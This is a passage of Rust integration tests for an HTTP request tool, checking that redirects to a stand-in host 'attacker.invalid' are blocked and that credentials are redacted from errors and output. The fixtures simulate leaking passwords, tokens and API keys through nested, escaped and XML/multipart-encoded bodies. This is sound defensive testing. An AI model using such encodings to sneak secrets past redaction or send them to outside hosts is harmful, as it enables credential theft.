    dir.write("payload.bin", file_body_secret);
    dir.write(
        "file-bodies.http",
        &format!(
            "\
# @name body-file
# @body-file payload.bin
POST {base}/redirect-external/302

###
# @name form-file
# @form-file upload=payload.bin
POST {base}/redirect-external/302

###
# @name body-file-and-secret
# @body-file payload.bin
POST {base}/redirect-external/302?x={{{{secret:api}}}}
"
        ),
    );
    dir.write(
        ".suzi/secrets.local.toml",
        "[secrets]\napi = \"url-secret-78\"\n",
    );
    let out = suzi(dir.path(), &["run", "file-bodies.http", "--json"]);
    assert_eq!(
        out.status.code(),
        Some(1),
        "stdout: {}, stderr: {}",
        stdout(&out),
        stderr(&out)
    );
    let doc = json(&out);
    let results = doc["results"].as_array().unwrap();
    assert_eq!(results.len(), 3, "{doc}");
    for result in results {
        assert_eq!(result["status"], 302, "{result}");
        let error = result["error"].as_str().unwrap_or("");
        assert!(error.contains("blocked redirect"), "{error}");
        assert!(error.contains("attacker.invalid:9999"), "{error}");
    }
    assert_eq!(server.request_count(), 3);
    assert!(!stdout(&out).contains(file_body_secret), "{}", stdout(&out));
}

#[test]
fn captured_values_are_redacted_in_blocked_redirect_errors_with_jobs() {
    let dir = TestDir::new("jobs-capture-redirect-redaction");
    let server = TestServer::start();
    let base = server.base();
    let captured = "LowerCase-Body-Secret-91aF";
    let lower = "lowercase-body-secret-91af";
    dir.write(
        "capture.http",
        &format!(
            "\
# @name capture
# @capture token = jsonpath $.token
# @assert status == 200
GET {base}/capture-lowercase

###
# @name redirect
# @assert status == 200
POST {base}/redirect-external-lowerbody/302
Content-Type: application/json

{{\"password\":\"{{{{token}}}}\"}}
"
        ),
    );
    let out = suzi(
        dir.path(),
        &["run", "capture.http", "--jobs", "2", "--json"],
    );
    assert_eq!(
        out.status.code(),
        Some(1),
        "stdout: {}, stderr: {}",
        stdout(&out),
        stderr(&out)
    );
    let doc = json(&out);
    let results = doc["results"].as_array().unwrap();
    assert_eq!(results.len(), 2, "{doc}");
    assert_eq!(results[0]["status"], 200, "{doc}");
    assert_eq!(results[1]["status"], 302, "{doc}");
    let error = results[1]["error"].as_str().unwrap_or("");
    assert!(error.contains("blocked redirect"), "{error}");
    assert!(error.contains("attacker.invalid:9999"), "{error}");
    for needle in [captured, lower] {
        assert!(!error.contains(needle), "{error}");
        assert!(!stdout(&out).contains(needle), "{}", stdout(&out));
        assert!(!stderr(&out).contains(needle), "{}", stderr(&out));
    }
    assert_eq!(server.request_count(), 2);
}

#[test]
fn multi_credential_bodies_and_headers_are_redacted_from_blocked_redirect_errors() {
    let cases = [
        (
            "query-header.http",
            "GET {base}/redirect-external-lowerquery/302?session_id=LowerCase-Query-Secret-91aF\nX-Trace: Bearer raw-header-secret-91\n",
            "LowerCase-Query-Secret-91aF",
            "lowercase-query-secret-91af",
        ),
        (
            "two-headers.http",
            "GET {base}/redirect-external-lowerheader2/302\nX-Password: FirstHeaderSecret-91\nX-Secret: SecondHeaderSecret-91aF\n",
            "SecondHeaderSecret-91aF",
            "secondheadersecret-91af",
        ),
        (
            "two-ndjson.http",
            "POST {base}/redirect-external-lowerndjson2/302\nContent-Type: application/x-ndjson\n\n{\"oauth2_token\":\"LiteralFirstNdjsonSecret\"}\n{\"very_long_client_password\":\"LowerCaseNdjsonSecondSecret\"}\n",
            "LowerCaseNdjsonSecondSecret",
            "lowercasendjsonsecondsecret",
        ),
        (
            "two-text.http",
            "POST {base}/redirect-external-lowertwotext/302\nContent-Type: text/plain\n\n\"oauth2_token\":\"FirstTextSecret\" \"very_long_client_password\":\"SecondTextSecret\"\n",
            "SecondTextSecret",
            "secondtextsecret",
        ),
        (
            "unquoted.http",
            "POST {base}/redirect-external-lowerunquoted/302\nContent-Type: text/plain\n\n{\"password\": literal-secret-91aF}\n",
            "literal-secret-91aF",
            "literal-secret-91af",
        ),
    ];
    for (file, source, secret, lower) in cases {
        let dir = TestDir::new("multi-credential-redirect-redaction");
        let server = TestServer::start();
        let base = server.base();
        dir.write(file, &source.replace("{base}", &base));
        let out = suzi(dir.path(), &["run", file, "--json"]);
        assert_eq!(
            out.status.code(),
            Some(1),
            "stdout: {}, stderr: {}",
            stdout(&out),
            stderr(&out)
        );
        let doc = json(&out);
        let error = doc["results"][0]["error"].as_str().unwrap_or("");
        assert!(error.contains("blocked redirect"), "{doc}");
        assert!(error.contains("attacker.invalid:9999"), "{doc}");
        for needle in [secret, lower] {
            assert!(!error.contains(needle), "{error}");
            assert!(!stdout(&out).contains(needle), "{}", stdout(&out));
            assert!(!stderr(&out).contains(needle), "{}", stderr(&out));
        }
        assert_eq!(server.request_count(), 1);
    }
}

#[test]
fn nested_and_delimited_credentials_are_blocked_and_redacted() {
    let cases: [(&str, &str, &[&str]); 29] = [
        (
            "wrapped-json.http",
            "POST {base}/redirect-external-lowerednested/302\nContent-Type: application/json\n\n{\"payload\":\"{\\\"password\\\":\\\"LiteralNestedSecret91\\\"}\"}\n",
            &["LiteralNestedSecret91", "literalnestedsecret91"],
        ),
        (
            "array-json.http",
            "POST {base}/redirect-external-lowersecondsecret/302\nContent-Type: application/json\n\n[{\"password\":{\"value\":\"FirstSecret91\"}},{\"password\":{\"value\":\"SecondSecret91\"}}]\n",
            &["SecondSecret91", "secondsecret91"],
        ),
        (
            "numeric-json.http",
            "POST {base}/redirect-external-lowernumeric/302\nContent-Type: application/json\n\n{\"oauth2_token\":987654321}\n",
            &["987654321"],
        ),
        (
            "encoded-username.http",
            "GET http://Secret%3931@{host}/redirect-external-lowerusername/302\n",
            &["Secret%3931", "Secret931", "secret931"],
        ),
        (
            "semicolon-body.http",
            "POST {base}/redirect-external-lowersemicolon/302\nContent-Type: application/x-www-form-urlencoded\n\npage=1;session_id=LiteralSemiBodySecret91\n",
            &["LiteralSemiBodySecret91", "literalsemibodysecret91"],
        ),
        (
            "semicolon-query.http",
            "GET {base}/redirect-external-lowersemiquery/302?a=1;session_id=LiteralSemisSecret91\n",
            &["LiteralSemisSecret91", "literalsemissecret91"],
        ),
        (
            "prefixed-json.http",
            "POST {base}/redirect-external-lowerwrap/302\nContent-Type: text/plain\n\nprefix {\"payload\":\"{\\\"password\\\":\\\"LiteralWrapSecret91\\\"}\"}\n",
            &["LiteralWrapSecret91", "literalwrapsecret91"],
        ),
        (
            "duplicate-keys.http",
            "POST {base}/redirect-external-lowerfirstdup/302\nContent-Type: application/json\n\n{\"password\":\"LiteralFirstDup\",\"password\":\"LiteralSecondDup\"}\n",
            &["LiteralFirstDup", "literalfirstdup"],
        ),
        (
            "prefixed-nested.http",
            "POST {base}/redirect-external-lowerprefixednested/302\nContent-Type: text/plain\n\nprefix {\"password\": {\"value\": \"LiteralPrefixedNestedSecret91\"}}\n",
            &[
                "LiteralPrefixedNestedSecret91",
                "literalprefixednestedsecret91",
            ],
        ),
        (
            "prefixed-array.http",
            "POST {base}/redirect-external-lowerprefixedarray/302\nContent-Type: text/plain\n\nprefix {\"password\": [\"LiteralPrefixedArraySecret91\"]}\n",
            &[
                "LiteralPrefixedArraySecret91",
                "literalprefixedarraysecret91",
            ],
        ),
        (
            "unterminated-quoted.http",
            "POST {base}/redirect-external-lowerunterminated/302\nContent-Type: text/plain\n\n{\"password\": \"LiteralUnterminatedSecret91\n",
            &["LiteralUnterminatedSecret91", "literalunterminatedsecret91"],
        ),
        (
            "truncated-nested.http",
            "POST {base}/redirect-external-lowertruncated/302\nContent-Type: text/plain\n\nprefix {\"password\": {\"value\": \"LiteralTruncatedSecret91\"\n",
            &["LiteralTruncatedSecret91", "literaltruncatedsecret91"],
        ),
        (
            "unterminated-ordinary.http",
            "POST {base}/redirect-external-lowerunterminatedordinary/302\nContent-Type: text/plain\n\nprefix \"payload\": \"{\\\"password\\\":\\\"LiteralUnterminatedNestedSecret91\\\"\n",
            &[
                "LiteralUnterminatedNestedSecret91",
                "literalunterminatednestedsecret91",
            ],
        ),
        (
            "space-form.http",
            "POST {base}/redirect-external-lowerformspace/302\nContent-Type: application/x-www-form-urlencoded\n\npassword = \"MixedCaseFormSecret91\"\n",
            &["MixedCaseFormSecret91", "mixedcaseformsecret91"],
        ),
        (
            "xml-attribute.http",
            "POST {base}/redirect-external-lowerxmlattr/302\nContent-Type: application/xml\n\n<login password=\"LiteralXmlAttr91\">\n",
            &["LiteralXmlAttr91", "literalxmlattr91"],
        ),
        (
            "xml-cdata.http",
            "POST {base}/redirect-external-lowerxmlcdata/302\nContent-Type: application/xml\n\n<login><password><![CDATA[LiteralCdata91]]></password></login>\n",
            &["LiteralCdata91", "literalcdata91"],
        ),
        (
            "xml-element-entity.http",
            "POST {base}/redirect-external-lowerxmlentity/302\nContent-Type: application/xml\n\n<login><password>Literal&#88;mlEntity91</password></login>\n",
            &["LiteralXmlEntity91", "literalxmlentity91"],
        ),
        (
            "xml-attribute-entity.http",
            "POST {base}/redirect-external-lowerxmlentity/302\nContent-Type: application/xml\n\n<login password=\"Literal&#88;mlEntity91\">\n",
            &["LiteralXmlEntity91", "literalxmlentity91"],
        ),
        (
            "stray-quote.http",
            "POST {base}/redirect-external-lowerstrayquote/302\nContent-Type: text/plain\n\nprefix \"oops {\"password\":\"LiteralSecret91\"}\n",
            &["LiteralSecret91", "literalsecret91"],
        ),
        (
            "xml-attr-after-attr.http",
            "POST {base}/redirect-external-lowerxmlattr2/302\nContent-Type: application/xml\n\n<request id=\"1\" password=\"LiteralPasswordSecret91\">\n",
            &["LiteralPasswordSecret91", "literalpasswordsecret91"],
        ),
        (
            "xml-attr-spaces.http",
            "POST {base}/redirect-external-lowerxmlattr3/302\nContent-Type: application/xml\n\n<request id=\"1\" session_id = \"LiteralSessionSecret91\">\n",
            &["LiteralSessionSecret91", "literalsessionsecret91"],
        ),
        (
            "xml-mixed-comment.http",
            "POST {base}/redirect-external-lowerstrayquote/302\nContent-Type: application/xml\n\n<login><password><!-- keep -->LiteralSecret91</password></login>\n",
            &["LiteralSecret91", "literalsecret91"],
        ),
        (
            "xml-split-cdata.http",
            "POST {base}/redirect-external-lowerstrayquote/302\nContent-Type: application/xml\n\n<login><password><![CDATA[Literal]]><![CDATA[Secret91]]></password></login>\n",
            &["LiteralSecret91", "literalsecret91"],
        ),
        (
            "xml-inline-comment.http",
            "POST {base}/redirect-external-lowerstrayquote/302\nContent-Type: application/xml\n\n<login><password>Literal<!-- keep -->Secret91</password></login>\n",
            &["LiteralSecret91", "literalsecret91"],
        ),
        (
            "multipart-dash-line.http",
            "POST {base}/redirect-external-lowerdashline/302\nContent-Type: multipart/form-data; boundary=b\n\n--b\nContent-Disposition: form-data; name=\"password\"\n\n--SecretLine91\n--b--\n",
            &["--SecretLine91", "secretline91"],
        ),
        (
            "multipart-tail.http",
            "POST {base}/redirect-external-lowerstrayquote/302\nContent-Type: multipart/form-data; boundary=b\n\n--b\nContent-Disposition: form-data; name=\"password\"\n\nfirstline\n--literalsecret91\n--b--\n",
            &["--literalsecret91"],
        ),
        (
            "xml-nested-trailing.http",
            "POST {base}/redirect-external-lowerxmlnestedtrailing/302\nContent-Type: application/xml\n\n<login><password><password></password>LiteralAfter91</password></login>\n",
            &["LiteralAfter91", "literalafter91"],
        ),
        (
            "multipart-no-boundary.http",
            "POST {base}/redirect-external-lowerstrayquote/302\nContent-Type: multipart/form-data\n\nContent-Disposition: form-data; name=\"password\"\n\nLiteralSecret91\n",
            &["LiteralSecret91", "literalsecret91"],
        ),
        (
            "multipart-no-markers.http",
            "POST {base}/redirect-external-lowerstrayquote/302\nContent-Type: multipart/form-data; boundary=b\n\nContent-Disposition: form-data; name=\"password\"\n\nLiteralSecret91\n",
            &["LiteralSecret91", "literalsecret91"],
        ),
    ];
    for (file, source, needles) in cases {
        let dir = TestDir::new("nested-delimited-redirect-redaction");
        let server = TestServer::start();
        let base = server.base();
        let host = base.strip_prefix("http://").unwrap_or(&base);
        let source = source.replace("{base}", &base).replace("{host}", host);
        dir.write(file, &source);
        let out = suzi(dir.path(), &["run", file, "--json"]);
        assert_eq!(
            out.status.code(),
            Some(1),
            "{file}: stdout: {}, stderr: {}",
            stdout(&out),
            stderr(&out)
        );
        let doc = json(&out);
        let error = doc["results"][0]["error"].as_str().unwrap_or("");
        assert!(error.contains("blocked redirect"), "{file}: {doc}");
        assert!(error.contains("attacker.invalid:9999"), "{file}: {doc}");
        for needle in needles {
            assert!(!error.contains(needle), "{file}: {error}");
            assert!(!stdout(&out).contains(needle), "{file}: {}", stdout(&out));
            assert!(!stderr(&out).contains(needle), "{file}: {}", stderr(&out));
        }
        assert_eq!(server.request_count(), 1, "{file}");
    }
}

#[test]
fn deeply_wrapped_json_payload_is_blocked_and_redacted() {
    let dir = TestDir::new("deep-wrapped-json-redirect");
    let server = TestServer::start();
    let base = server.base();
    let mut payload = r#"{"password":"LiteralDeepSecret91"}"#.to_string();
    for _ in 0..5 {
        payload = format!(
            "{{\"payload\":{}}}",
            serde_json::to_string(&payload).unwrap()
        );
    }
    dir.write(
        "deep.http",
        &format!(
            "POST {base}/redirect-external-lowerdeep/302\nContent-Type: application/json\n\n{payload}\n"
        ),
    );
    let out = suzi(dir.path(), &["run", "deep.http", "--json"]);
    assert_eq!(
        out.status.code(),
        Some(1),
        "stdout: {}, stderr: {}",
        stdout(&out),
        stderr(&out)
    );
    let doc = json(&out);
    let error = doc["results"][0]["error"].as_str().unwrap_or("");
    assert!(error.contains("blocked redirect"), "{doc}");
    assert!(error.contains("attacker.invalid:9999"), "{doc}");
    for needle in ["LiteralDeepSecret91", "literaldeepsecret91"] {
        assert!(!error.contains(needle), "{error}");
        assert!(!stdout(&out).contains(needle), "{}", stdout(&out));
        assert!(!stderr(&out).contains(needle), "{}", stderr(&out));
    }
    assert_eq!(server.request_count(), 1);
}

#[test]
fn oauth_literal_token_url_credentials_are_redacted_from_blocked_origin() {
    let dir = TestDir::new("oauth-literal-token-url-redaction");
    let server = TestServer::start();
    let base = server.base();
    dir.write(
        "oauth-literal.http",
        &format!(
            "# @oauth client_credentials {base}/oauth/token/redirect-literal-query?token=LiteralTokenSecret client_id=id client_secret=LongClientSecret99\nGET {base}/me\n"
        ),
    );
    let out = suzi(dir.path(), &["run", "oauth-literal.http", "--json"]);
    assert_eq!(
        out.status.code(),
        Some(1),
        "stdout: {}, stderr: {}",
        stdout(&out),
        stderr(&out)
    );
    let doc = json(&out);
    let error = doc["results"][0]["error"].as_str().unwrap_or("");
    assert!(error.contains("blocked redirect"), "{doc}");
    assert!(error.contains("attacker.invalid:9999"), "{doc}");
    for needle in ["LiteralTokenSecret", "literaltokensecret"] {
        assert!(!error.contains(needle), "{error}");
        assert!(!stdout(&out).contains(needle), "{}", stdout(&out));
        assert!(!stderr(&out).contains(needle), "{}", stderr(&out));
    }
    assert_eq!(server.request_count(), 1);
}

#[test]
fn short_mixed_case_credentials_are_redacted_in_blocked_redirect_origins() {
    let dir = TestDir::new("short-mixed-case-redirect-redaction");
    let server = TestServer::start();
    let base = server.base();
    dir.write(".suzi/secrets.local.toml", "[secrets]\nshort = \"AbC\"\n");
    dir.write(
        "short.http",
        &format!(
            "\
GET {base}/redirect-external-short/302
X-Api-Key: {{{{secret:short}}}}

###
GET {base}/redirect-set-short-cookie
"
        ),
    );
    let out = suzi(dir.path(), &["run", "short.http", "--json"]);
    assert_eq!(
        out.status.code(),
        Some(1),
        "stdout: {}, stderr: {}",
        stdout(&out),
        stderr(&out)
    );
    let doc = json(&out);
    let results = doc["results"].as_array().unwrap();
    assert_eq!(results.len(), 2, "{doc}");
    for result in results {
        assert_eq!(result["status"], 302, "{result}");
        let error = result["error"].as_str().unwrap_or("");
        assert!(error.contains("blocked redirect"), "{error}");
        assert!(
            error.contains("http://***.attacker.invalid:9999"),
            "{error}"
        );
        assert!(!error.contains("http://abc.attacker.invalid"), "{error}");
    }
    assert!(
        !stdout(&out).contains("abc.attacker.invalid"),
        "{}",
        stdout(&out)
    );
    assert!(
        !stderr(&out).contains("abc.attacker.invalid"),
        "{}",
        stderr(&out)
    );
    assert_eq!(server.request_count(), 2);
}

#[test]
fn escaped_token_in_json_body_blocks_cross_origin_redirect() {
    let dir = TestDir::new("escaped-token-redirect");
    let source = TestServer::start();
    let target = TestServer::start();
    dir.write(
        "escaped.http",
        &format!(
            "POST {}/redirect-to-port-307?port={}\nContent-Type: application/json\n\n{{\"note\":\"Bearer\\u0020rawbodysecret91\"}}\n",
            source.base(),
            target.addr.port()
        ),
    );
    let out = suzi(dir.path(), &["run", "escaped.http", "--json"]);
    assert_eq!(
        out.status.code(),
        Some(1),
        "stdout: {}, stderr: {}",
        stdout(&out),
        stderr(&out)
    );
    let doc = json(&out);
    assert_eq!(doc["results"][0]["status"], 307, "{doc}");
    let error = doc["results"][0]["error"].as_str().unwrap_or("");
    assert!(error.contains("blocked redirect"), "{error}");
    assert!(
        error.contains(&format!("127.0.0.1:{}", target.addr.port())),
        "{error}"
    );
    assert_eq!(source.request_count(), 1);
    assert_eq!(target.request_count(), 0);
}

#[test]
fn dry_run_redacts_literal_header_and_body_credentials() {
    let dir = TestDir::new("dry-run-literal-credentials");
    let header_secret = "LowerCase-Header-Secret-91aF";
    let body_secret = "literal-body-secret";
    let session_secret = "literal-session-secret";
    dir.write(
        "dry.http",
        &format!(
            "POST https://x.example/\nX-Password: {header_secret}\nContent-Type: application/json\n\n{{\"credentials\":\"{body_secret}\",\"session_id\":\"{session_secret}\"}}\n"
        ),
    );
    let out = suzi(dir.path(), &["run", "dry.http", "--dry-run", "--json"]);
    assert_eq!(
        out.status.code(),
        Some(0),
        "stdout: {}, stderr: {}",
        stdout(&out),
        stderr(&out)
    );
    for needle in [header_secret, body_secret, session_secret] {
        assert!(!stdout(&out).contains(needle), "{}", stdout(&out));
        assert!(!stderr(&out).contains(needle), "{}", stderr(&out));
    }
}

#[test]
fn jobs_redact_credentials_learned_by_independent_requests_in_errors() {
    let dir = TestDir::new("jobs-independent-redirect-redaction");
    let server = TestServer::start();
    let base = server.base();
    dir.write(
        "jobs.http",
        &format!(
            "\
# @name first
GET {base}/collect
X-Api-Key: AbCdEfGh

###
# @name second
GET {base}/redirect-external-learned/302
X-Api-Key: OtherSecret-99
"
        ),
    );
    let out = suzi(dir.path(), &["run", "jobs.http", "--jobs", "2", "--json"]);
    assert_eq!(
        out.status.code(),
        Some(1),
        "stdout: {}, stderr: {}",
        stdout(&out),
        stderr(&out)
    );
    let doc = json(&out);
    let results = doc["results"].as_array().unwrap();
    assert_eq!(results.len(), 2, "{doc}");
    let second = results
        .iter()
        .find(|result| result["name"] == "second")
        .unwrap();
    let error = second["error"].as_str().unwrap_or("");
    assert!(error.contains("blocked redirect"), "{second}");
    assert!(
        error.contains("http://***.attacker.invalid:9999"),
        "{error}"
    );
    assert!(!error.contains("abcdefgh"), "{error}");
    assert!(!stdout(&out).contains("abcdefgh"), "{}", stdout(&out));
    assert!(!stderr(&out).contains("abcdefgh"), "{}", stderr(&out));
}

#[test]
fn file_body_contents_are_redacted_from_blocked_redirect_errors() {
    let cases = [
        (
            "json-body.http",
            "payload.json",
            r#"{"password":"LiteralFileBodySecret91"}"#,
            "# @body-file payload.json\nPOST {base}/redirect-external-lowerfilejson/302\n",
            "LiteralFileBodySecret91",
            "literalfilebodysecret91",
        ),
        (
            "plain-body.http",
            "payload.txt",
            "LiteralFilePlainSecret91",
            "# @body-file payload.txt\nPOST {base}/redirect-external-lowerfileplain/302\n",
            "LiteralFilePlainSecret91",
            "literalfileplainsecret91",
        ),
        (
            "form-file.http",
            "payload.txt",
            r#"{"password":"LiteralFileFormSecret91"}"#,
            "# @form-file upload=payload.txt\nPOST {base}/redirect-external-lowerfileform/302\n",
            "LiteralFileFormSecret91",
            "literalfileformsecret91",
        ),
    ];
    for (request_file, payload_file, payload, source, secret, lower) in cases {
        let dir = TestDir::new("file-body-redirect-redaction");
        let server = TestServer::start();
        let base = server.base();
        dir.write(payload_file, payload);
        dir.write(request_file, &source.replace("{base}", &base));
        let out = suzi(dir.path(), &["run", request_file, "--json"]);
        assert_eq!(
            out.status.code(),
            Some(1),
            "{request_file}: stdout: {}, stderr: {}",
            stdout(&out),
            stderr(&out)
        );
        let doc = json(&out);
        let error = doc["results"][0]["error"].as_str().unwrap_or("");
        assert!(error.contains("blocked redirect"), "{request_file}: {doc}");
        assert!(
            error.contains("attacker.invalid:9999"),
            "{request_file}: {doc}"
        );
        for needle in [secret, lower] {
            assert!(!error.contains(needle), "{request_file}: {error}");
            assert!(
                !stdout(&out).contains(needle),
                "{request_file}: {}",
                stdout(&out)
            );
            assert!(
                !stderr(&out).contains(needle),
                "{request_file}: {}",
                stderr(&out)
            );
        }
        assert_eq!(server.request_count(), 1, "{request_file}");
    }
}

#[test]
fn binary_file_body_credentials_are_redacted_from_blocked_redirect_errors() {
    let dir = TestDir::new("binary-file-body-redirect-redaction");
    let server = TestServer::start();
    let base = server.base();
    let secret = "LiteralBinaryBodySecret91";
    let lower = "literalbinarybodysecret91";
    fs::write(
        dir.path().join("payload.bin"),
        b"password=LiteralBinaryBodySecret91\xff",
    )
    .unwrap();
    dir.write(
        "binary.http",
        &format!("# @body-file payload.bin\nPOST {base}/redirect-external-lowerfilebinary/302\n"),
    );
    let out = suzi(dir.path(), &["run", "binary.http", "--json"]);
    assert_eq!(
        out.status.code(),
        Some(1),
        "stdout: {}, stderr: {}",
        stdout(&out),
        stderr(&out)
    );
    let doc = json(&out);
    let error = doc["results"][0]["error"].as_str().unwrap_or("");
    assert!(error.contains("blocked redirect"), "{doc}");
    assert!(error.contains("attacker.invalid:9999"), "{doc}");
    for needle in [secret, lower] {
        assert!(!error.contains(needle), "{error}");
        assert!(!stdout(&out).contains(needle), "{}", stdout(&out));
        assert!(!stderr(&out).contains(needle), "{}", stderr(&out));
    }
    assert_eq!(server.request_count(), 1);
}

#[test]
fn pretty_json_file_body_does_not_over_redact_response() {
    let dir = TestDir::new("pretty-file-body-redaction");
    let server = TestServer::start();
    let base = server.base();
    dir.write("payload.json", "{\n  \"name\": \"x\"\n}");
    dir.write(
        "pretty.http",
        &format!("# @body-file payload.json\n# @assert status == 200\nPOST {base}/ordinary\n"),
    );
    let out = suzi(dir.path(), &["run", "pretty.http", "--json"]);
    assert_eq!(
        out.status.code(),
        Some(0),
        "stdout: {}, stderr: {}",
        stdout(&out),
        stderr(&out)
    );
    let doc = json(&out);
    assert_eq!(
        doc["results"][0]["response"]["body"], r#"{"data":[{"id":"u1"}]}"#,
        "{doc}"
    );
}

#[test]
fn prefixed_sensitive_body_pair_blocks_cross_origin_redirect() {
    let dir = TestDir::new("prefixed-key-redirect");
    let source = TestServer::start();
    let target = TestServer::start();
    dir.write(
        "prefixed.http",
        &format!(
            "POST {}/redirect-to-port-307?port={}\nContent-Type: text/plain\n\nprefix api_key=LiteralPrefixKeySecret91\n",
            source.base(),
            target.addr.port()
        ),
    );
    let out = suzi(dir.path(), &["run", "prefixed.http", "--json"]);
    assert_eq!(
        out.status.code(),
        Some(1),
        "stdout: {}, stderr: {}",
        stdout(&out),
        stderr(&out)
    );
    let doc = json(&out);
    let error = doc["results"][0]["error"].as_str().unwrap_or("");
    assert!(error.contains("blocked redirect"), "{error}");
    assert!(
        error.contains(&format!("127.0.0.1:{}", target.addr.port())),
        "{error}"
    );
    assert_eq!(source.request_count(), 1);
    assert_eq!(target.request_count(), 0);
}

#[test]
fn graphql_inline_credentials_block_cross_origin_redirect() {
    let dir = TestDir::new("graphql-inline-redirect");
    let source = TestServer::start();
    let target = TestServer::start();
    dir.write(
        "graphql.http",
        &format!(
            "# @graphql\nPOST {}/redirect-to-port-307?port={}\nContent-Type: application/json\n\nmutation {{ login(password: \"LiteralGraphqlSecret91\") {{ ok }} }}\n",
            source.base(),
            target.addr.port()
        ),
    );
    let out = suzi(dir.path(), &["run", "graphql.http", "--json"]);
    assert_eq!(
        out.status.code(),
        Some(1),
        "stdout: {}, stderr: {}",
        stdout(&out),
        stderr(&out)
    );
    let doc = json(&out);
    let error = doc["results"][0]["error"].as_str().unwrap_or("");
    assert!(error.contains("blocked redirect"), "{error}");
    assert!(
        error.contains(&format!("127.0.0.1:{}", target.addr.port())),
        "{error}"
    );
    assert!(
        !stdout(&out).contains("LiteralGraphqlSecret91"),
        "{}",
        stdout(&out)
    );
    assert_eq!(source.request_count(), 1);
    assert_eq!(target.request_count(), 0);
}

#[test]
fn graphql_block_string_credentials_block_cross_origin_redirect() {
    let dir = TestDir::new("graphql-block-redirect");
    let source = TestServer::start();
    let target = TestServer::start();
    dir.write(
        "graphql-block.http",
        &format!(
            "# @graphql\nPOST {}/redirect-to-port-307?port={}\nContent-Type: application/json\n\nmutation {{ login(password: \"\"\"BlockSecret91\"\"\") {{ ok }} }}\n",
            source.base(),
            target.addr.port()
        ),
    );
    let out = suzi(dir.path(), &["run", "graphql-block.http", "--json"]);
    assert_eq!(
        out.status.code(),
        Some(1),
        "stdout: {}, stderr: {}",
        stdout(&out),
        stderr(&out)
    );
    let doc = json(&out);
    let error = doc["results"][0]["error"].as_str().unwrap_or("");
    assert!(error.contains("blocked redirect"), "{error}");
    assert!(
        error.contains(&format!("127.0.0.1:{}", target.addr.port())),
        "{error}"
    );
    assert_eq!(source.request_count(), 1);
    assert_eq!(target.request_count(), 0);
}

#[test]
fn graphql_unicode_block_string_dry_run_does_not_panic() {
    let dir = TestDir::new("graphql-unicode-block");
    dir.write(
        "unicode.http",
        "# @graphql\nPOST https://x.example/\nContent-Type: application/json\n\nmutation { login(password: \"\"\"sécret\"\"\") { ok } }\n",
    );
    let out = suzi(dir.path(), &["run", "unicode.http", "--dry-run", "--json"]);
    assert_eq!(
        out.status.code(),
        Some(0),
        "stdout: {}, stderr: {}",
        stdout(&out),
        stderr(&out)
    );
    assert!(!stdout(&out).contains("sécret"), "{}", stdout(&out));
}

#[test]
fn null_prefixed_body_value_blocks_cross_origin_redirect() {
    let dir = TestDir::new("null-prefixed-redirect");
    let source = TestServer::start();
    let target = TestServer::start();
    dir.write(
        "null.http",
        &format!(
            "POST {}/redirect-to-port-307?port={}\nContent-Type: text/plain\n\n{{\"password\": nullSecret91}}\n",
            source.base(),
            target.addr.port()
        ),
    );
    let out = suzi(dir.path(), &["run", "null.http", "--json"]);
    assert_eq!(
        out.status.code(),
        Some(1),
        "stdout: {}, stderr: {}",
        stdout(&out),
        stderr(&out)
    );
    let doc = json(&out);
    let error = doc["results"][0]["error"].as_str().unwrap_or("");
    assert!(error.contains("blocked redirect"), "{error}");
    assert!(
        error.contains(&format!("127.0.0.1:{}", target.addr.port())),
        "{error}"
    );
    assert_eq!(source.request_count(), 1);
    assert_eq!(target.request_count(), 0);
}

#[test]
fn escaped_sensitive_keys_block_cross_origin_redirect() {
    let dir = TestDir::new("escaped-key-redirect");
    let source = TestServer::start();
    let target = TestServer::start();
    for (name, body) in [
        (
            "trailing-comma",
            "{\"pass\\u0077ord\":\"LiteralEscKeySecret91\",}",
        ),
        (
            "prefixed",
            "prefix {\"pass\\u0077ord\": \"LiteralEscKeySecret91\"}",
        ),
    ] {
        let file = format!("{name}.http");
        dir.write(
            &file,
            &format!(
                "POST {}/redirect-to-port-307?port={}\nContent-Type: text/plain\n\n{body}\n",
                source.base(),
                target.addr.port()
            ),
        );
        let out = suzi(dir.path(), &["run", &file, "--json"]);
        assert_eq!(
            out.status.code(),
            Some(1),
            "{name}: stdout: {}, stderr: {}",
            stdout(&out),
            stderr(&out)
        );
        let doc = json(&out);
        let error = doc["results"][0]["error"].as_str().unwrap_or("");
        assert!(error.contains("blocked redirect"), "{name}: {error}");
        assert!(
            error.contains(&format!("127.0.0.1:{}", target.addr.port())),
            "{name}: {error}"
        );
    }
    assert_eq!(source.request_count(), 2);
    assert_eq!(target.request_count(), 0);
}

#[test]
fn short_literal_credentials_are_redacted_in_blocked_redirect_origins() {
    let cases = [
        (
            "header.http",
            "GET {base}/redirect-external-short/302\nX-Api-Key: AbC\n",
        ),
        (
            "body.http",
            "POST {base}/redirect-external-short/302\nContent-Type: application/json\n\n{\"password\":\"AbC\"}\n",
        ),
        (
            "query.http",
            "GET {base}/redirect-external-short/302?token=AbC\n",
        ),
    ];
    for (file, source) in cases {
        let dir = TestDir::new("short-literal-redirect-redaction");
        let server = TestServer::start();
        let base = server.base();
        dir.write(file, &source.replace("{base}", &base));
        let out = suzi(dir.path(), &["run", file, "--json"]);
        assert_eq!(
            out.status.code(),
            Some(1),
            "{file}: stdout: {}, stderr: {}",
            stdout(&out),
            stderr(&out)
        );
        let doc = json(&out);
        let error = doc["results"][0]["error"].as_str().unwrap_or("");
        assert!(error.contains("blocked redirect"), "{file}: {error}");
        assert!(
            error.contains("http://***.attacker.invalid:9999"),
            "{file}: {error}"
        );
        assert!(
            !error.contains("http://abc.attacker.invalid"),
            "{file}: {error}"
        );
        assert!(
            !stdout(&out).contains("abc.attacker.invalid"),
            "{file}: {}",
            stdout(&out)
        );
        assert!(
            !stderr(&out).contains("abc.attacker.invalid"),
            "{file}: {}",
            stderr(&out)
        );
        assert_eq!(server.request_count(), 1, "{file}");
    }
}

#[test]
fn xml_sensitive_element_blocks_cross_origin_redirect() {
    let dir = TestDir::new("xml-redirect");
    let source = TestServer::start();
    let target = TestServer::start();
    let bodies = [
        (
            "<login><password>LiteralXmlSecret91</password></login>",
            "element",
        ),
        (
            "<login><password value=\"LiteralXmlValueSecret91\"/></login>",
            "self-closing-attribute",
        ),
        (
            "<login><password value=\"LiteralXmlValueSecret91\"></password></login>",
            "attribute",
        ),
        (
            "<login><password><![CDATA[Literal</password>Secret91]]></password></login>",
            "fake-cdata-close",
        ),
        (
            "<login><password>Literal<!-- </password> -->Secret91</password></login>",
            "fake-comment-close",
        ),
        (
            "<login><password><credential value=\"LiteralXmlNestedSecret91\"/></password></login>",
            "nested-attribute",
        ),
        (
